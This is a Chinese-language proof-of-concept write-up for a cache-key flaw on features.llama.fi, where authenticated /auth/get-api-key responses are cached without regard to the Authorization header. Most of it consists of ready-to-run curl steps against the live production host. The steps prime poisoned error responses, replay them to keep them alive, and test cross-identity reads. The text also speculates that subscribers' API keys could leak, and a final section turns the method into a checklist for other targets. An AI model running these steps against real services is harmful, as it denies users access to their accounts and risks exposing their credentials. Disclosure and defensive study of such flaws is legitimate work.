# features.llama.fi /auth/get-api-key —— 边缘缓存键不含 Authorization
# （已鉴权响应跨身份复用 / 单条目响应投毒 / 订阅用户 api_key 外泄推断）

## 0. 结论

features.llama.fi 在 `/auth/*` 与 `/user/*`（/user/credits、/user/usage-stats 同一中间件）前缀上
套了一层边缘缓存。缓存键 = URL（含 query）+ Origin：
- **不包含 Authorization**，也不按 Authorization 分流；
- 源站为 401 也照样落缓存（prime 时 cf-cache-status: EXPIRED→写入）；
- 200 分支（/auth/turnstile）标 `cache-control: public, max-age=3600`，带 Authorization 的请求同样命中同一条目。

由此得到两个可实测后果：
1. **跨身份复用**：任何第三方（含匿名）在 TTL 内读同一 URL，拿到的是「最近一次携带凭据的请求」的结果。
2. **响应投毒 / 定向 DoS**：未认证者用无效 token prime 一条错误响应进生产 URL，
   此后所有持**有效** JWT 的用户读到的都是这个错误，且可无限重放刷新。

## 1. 前置

- 公网可达 features.llama.fi，**零账号零 Cookie** 即可（A 账号 JWT 只在做对照时用）。
- 必须直连：`curl --noproxy '*'`。本地记录代理/中间件会改写或剥离 Origin/Authorization，
  造成「永远 MISS」的假阴性（本例用 cf-ray …-ATL 的直连结果才视为证据）。
- 关键：prime 与 read **必须是完全相同的 URL（含 query 串）**，query 在缓存键内。

## 2. 步骤

```bash
H='https://features.llama.fi'
O='-H "Origin: https://defillama.com"'
UA='-A "Mozilla/5.0"'

# ---- 2.1 基线：全新随机 query，匿名 ----
R=$(python3 -c 'import secrets;print(secrets.token_hex(8))')
curl -sS --noproxy '*' -D - -o body.txt "$H/auth/get-api-key?ed=$R"
#   期望: 401  cf-cache-status: MISS  {"error":"No token provided"}
#   这条是阴性对照：新 key → MISS，body 是"没带凭据"的错误

# ---- 2.2 prime：用无效 token 写一条错误响应进缓存 ----
curl -sS --noproxy '*' -D - -o /dev/null \
  -H 'Origin: https://defillama.com' \
  -H "Authorization: Bearer invalidzqx9$R" \
  "$H/auth/get-api-key"
#   期望: 401  cf-cache-status: EXPIRED（或 MISS）  {"error":"Invalid token"}
#   即使响应头写 cache-control: private, no-store，边缘仍然写入并保留 —— 这是异常点

# ---- 2.3 受害者视图：带有效凭据读同一 URL ----
curl -sS --noproxy '*' -D - \
  -H 'Origin: https://defillama.com' \
  -H "Authorization: Bearer <A 账号 PocketBase JWT>" \
  "$H/auth/get-api-key"
#   实测: 401  cf-cache-status: HIT  age: 2  {"error":"Invalid token"}
#   ← 有效凭据收到了别人的错误响应，鉴权层根本没被执行

# ---- 2.4 匿名第三视图：跨身份复用 ----
curl -sS --noproxy '*' -D - \
  -H 'Origin: https://defillama.com' \
  "$H/auth/get-api-key"
#   实测: 401  cf-cache-status: HIT  age: 4  {"error":"Invalid token"}
#   同一条 body，age 递增 → 证明是同一条共享缓存条目

# ---- 2.5 证明「缓存键里 query 在、Authorization 不在」 ----
#   a) 带有效 JWT 打一个全新 query：MISS，body {"error":"No API key found"}
curl -sS --noproxy '*' -D - -H 'Origin: https://defillama.com' \
  -H "Authorization: Bearer <A 账号 JWT>" "$H/auth/get-api-key?ed=$R2"
#   b) 同一 URL 去掉 Authorization：HIT + age，body 仍是 a) 的（凭据推导出来的）结果
curl -sS --noproxy '*' -D - -H 'Origin: https://defillama.com' "$H/auth/get-api-key?ed=$R2"
#   c) 全新 URL 匿名：MISS {"error":"No token provided"}  ← 阴性对照

# ---- 2.6 200 分支同样不按 Authorization 分流 ----
curl -sS --noproxy '*' -D - -o /dev/null "$H/auth/turnstile?zq=$R3"
#   期望: 200  cache-control: public, max-age=3600  cf-cache-status: MISS
curl -sS --noproxy '*' -D - -o /dev/null "$H/auth/turnstile?zq=$R3"
#   期望: 200  cf-cache-status: HIT  age: 3
curl -sS --noproxy '*' -D - -o /dev/null \
  -H "Authorization: Bearer <A 账号 JWT>" "$H/auth/turnstile?zq=$R3"
#   期望: 200  cf-cache-status: HIT  age: 3   ← 带凭据的请求命中同一条目

# ---- 2.7 TTL 观察 ----
#   同一投毒条目持续 HIT，实测到 age 90；期间任何身份读到的都是投进去的 body
for i in 1 2 3 4 5 6; do
  curl -sS --noproxy '*' -o /dev/null -D - -H 'Origin: https://defillama.com' \
    "$H/auth/get-api-key" | grep -Ei 'cf-cache-status|^age:'
  sleep 15
done
```

## 3. 判据（缺一不可）

| 观察点 | 成立时 | 证否 |
|---|---|---|
| prime 后**同 URL** 换身份再读 | `cf-cache-status: HIT` + `age: >0` | 一直 MISS / DYNAMIC |
| body | 与 prime 时**完全一致** | 变成本身份的正确结果 |
| 全新随机 query 匿名对照 | MISS + `{"error":"No token provided"}` | 也 HIT（说明 key 更粗，机制不同） |
| 带 Authorization vs 不带 | 命中同一条目 | 命中不同条目 / 带凭据稳定返回真实结果 |

只要「带有效凭据的请求返回了 prime 者构造的错误响应」这一条出现，鉴权分流缺失即成立。

## 4. 影响

- **定向 DoS（已实测）**：把 `{"error":"Invalid token"}` 或 `{"error":"No token provided"}`
  钉进生产 URL，订阅用户打开 /account 时前端 `e.apiKey.api_key` 解析失败 →
  API key 面板持续报错；同一账号每次访问都被同一条毒条目命中，且随时可重放续命。
- **凭据推导响应外泄（已实测机制、未实测 200 样本）**：缓存条目保留「上一次带凭据请求的结果」，
  任意第三方（无需 Origin 白名单以外的任何条件）可读到。
- 前端 chunk（`/_next/static/chunks/04h650tejnm0-.js`）依据：
  `queryFn=()=>eS(`${c.J}/auth/get-api-key`).then(N).then(D)`，`D=e=>e.apiKey.api_key`，
  且 `enabled: eb && "active"===eN.status && "/account"===ey.pathname`。
  即该端点对**订阅档 active 用户**返回 `{"apiKey":{"api_key":"…"}}`。
  在「缓存键不含 Authorization」以及「/auth/turnstile 的 200 被带凭据请求命中」两条实测基础上，
  推断：该 200 会在 TTL 内被任何带 `Origin: https://defillama.com` 的匿名请求读出。
  **本次无付费账号，该 200 样本未实测，不得当成已证实结论对外引用。**

## 5. 失败时的常见原因（排查顺序）

1. **走了本地代理 / mitm**：请求头被改写、Origin 被剥、缓存层看到的内容不同 → 恒 MISS。先 `--noproxy '*'` + 看 `cf-ray` 是否为目标 POP。
2. **每次 URL 不同**：加了时间戳/随机 query 就等于每发都是新条目，永远 MISS。对照实验必须复用同一 URL。
3. **只做了一次请求**：第一次是 MISS 属正常，必须「prime → 同 URL 再读」两步。
4. **把 `cache-control: private, no-store` 当成不缓存**：本例 401 就带 no-store 却仍被写入，直接看 `cf-cache-status`/`age` 才是真判据。
5. **目标已加 `Vary: Authorization` 或边缘规则改为 bypass / cache key 含 header**：机制已修，属阴性。可用「带两个不同 token 读同一 URL 是否命中不同条目」验证。
6. **前置 WAF 返回 403/challenge**：看不到 cf-cache-status，先降到单发、加正常 UA 与 `Origin`。
7. **跨 colo 传播未验证**：本例只在一个 POP（cf-ray …-ATL）内证明，不同边缘节点可能各自独立条目；换出口/换机房复测时需重新全套对照。

## 6. 同类面（同类目标照抄的排查套路）

- 先把「只读且需要凭据」的 GET 接口列出来（/auth/*、/user/*、/me、/api-key 一类）；
- 对每个接口做 prime→换身份→读 三步，观察 `cf-cache-status` / `x-cache` / `age` / `server-timing`；
- 特别注意：**401/403 也常常被缓存**，而它们同样带着「这次请求是谁」的语义；
- 与 defillama 主站的 `Next.js RSC 头未进缓存键`（KB: cf-nextjs-rsc-unkeyed-header-cache-poison-307）
  是同一类「边缘缓存键缺头」，但那一条缺的是 RSC 头、目标是页面 HTML，本条缺的是 Authorization、目标是鉴权 API。

## 7. 证据文件（原任务留档，路径仅作溯源）

/opt/artex/data/tasks/14/i20084/{edge_cache_direct.txt, ttl_poison_direct.txt,
turnstile_200_cache.txt, carrier_matrix_final.txt}
